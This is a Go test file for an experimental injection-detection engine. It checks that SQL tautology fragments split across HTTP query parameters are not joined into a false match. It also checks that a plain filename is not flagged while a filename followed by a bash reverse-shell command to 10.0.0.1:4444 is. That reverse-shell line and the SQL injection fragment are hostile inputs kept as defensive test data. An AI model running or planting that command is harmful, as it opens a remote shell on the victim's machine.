//go:build minirehs_regions

package secvec_tests

import (
	"testing"

	"github.com/yaklang/minirehs/morpheme"
	"github.com/yaklang/secvec"
)

func TestHTTPMultiFieldTransportIsolationNoCrossFieldFalseConcat(t *testing.T) {
	eng, err := secvec.NewExperimentalMorphemeEngine(nil)
	if err != nil {
		t.Fatalf("NewExperimentalMorphemeEngine: %v", err)
	}
	mws := morpheme.NewWorkspace()
	var hws secvec.HTTPRegionWorkspace
	defer hws.Close()

	// Two adjacent HTTP query parameters: a="1' OR 1" and b="=1--"
	// Neither parameter alone is a valid tautology predicate, and TransportBoundary
	// forbids concatenating param `a` and param `b` into `1' OR 1=1--`!
	framed, err := secvec.FrameModeBytes("query", "note=hello&math_left=1%2B&math_right=2%3D3")
	if err != nil {
		t.Fatal(err)
	}
	out, err := eng.EvaluateInto("query", framed, secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, &hws)
	if err != nil {
		t.Fatal(err)
	}
	if out.SidecarVec[morpheme.DimTruthConstantTrue] != 0 {
		t.Fatalf("cross-HTTP-field false concatenation detected: TruthConstantTrue=%v",
			out.SidecarVec[morpheme.DimTruthConstantTrue])
	}
}

func TestPureSingleFilenameDecollisionWithoutBlindTechDocBypass(t *testing.T) {
	eng, err := secvec.NewExperimentalMorphemeEngine(nil)
	if err != nil {
		t.Fatal(err)
	}
	mws := morpheme.NewWorkspace()

	// Known B0 CMDi false positive from baseline report: "image_001.png"
	outB5, err := eng.EvaluateInto("payload", []byte("image_001.png"), secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, nil)
	if err != nil {
		t.Fatal(err)
	}
	if outB5.DetectorAlert {
		t.Fatalf("expected pure filename 'image_001.png' not to alert in B5, got Family=%q Basis=%q",
			outB5.Family, outB5.Basis)
	}

	// Real command execution with filename MUST still alert!
	outAttack, err := eng.EvaluateInto("payload", []byte("image_001.png; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"), secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !outAttack.DetectorAlert {
		t.Fatalf("expected command injection after filename to alert!")
	}
}
